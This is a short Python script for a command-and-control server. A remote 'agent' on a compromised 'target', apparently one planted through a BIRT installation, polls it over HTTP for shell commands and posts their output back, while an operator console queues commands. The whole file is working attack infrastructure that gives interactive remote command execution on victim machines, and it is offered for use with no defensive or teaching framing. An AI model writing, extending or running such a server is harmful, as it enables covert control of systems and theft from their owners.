#!/usr/bin/env python3
from http.server import BaseHTTPRequestHandler, HTTPServer
import urllib.parse
import threading
import queue
import time

HOST = "0.0.0.0"
PORT = 8000

cmd_queue = queue.Queue()
out_queue = queue.Queue()

class C2Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        # Agent asks for a command
        try:
            cmd = cmd_queue.get(timeout=0.5)
        except queue.Empty:
            cmd = ""
        self.send_response(200)
        self.end_headers()
        self.wfile.write(cmd.encode("utf-8"))

    def do_POST(self):
        # Agent posts output
        length = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(length).decode("utf-8")
        parsed = urllib.parse.parse_qs(body)
        output = parsed.get("output", [""])[0]
        out_queue.put(output)
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"OK")

    def log_message(self, format, *args):
        # Quiet
        pass

def console():
    print("\n=== Interactive C2 Console (curl‑based agent) ===")
    print("Type commands, output appears below.\n")
    while True:
        try:
            cmd = input("$> ").strip()
            if cmd.lower() == "exit":
                break
            if not cmd:
                continue
            cmd_queue.put(cmd)
            # Wait for output (timeout 10 sec)
            try:
                output = out_queue.get(timeout=10)
                print(output)
            except queue.Empty:
                print("[!] No output within 10 seconds. Check agent logs on target (/tmp/birt_agent.log).")
        except (KeyboardInterrupt, EOFError):
            break

if __name__ == "__main__":
    server = HTTPServer((HOST, PORT), C2Handler)
    threading.Thread(target=console, daemon=True).start()
    print(f"C2 server running on http://{HOST}:{PORT}")
    print("Update C2_URL in BIRT agent HTTPS URL.\n")
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        server.server_close()
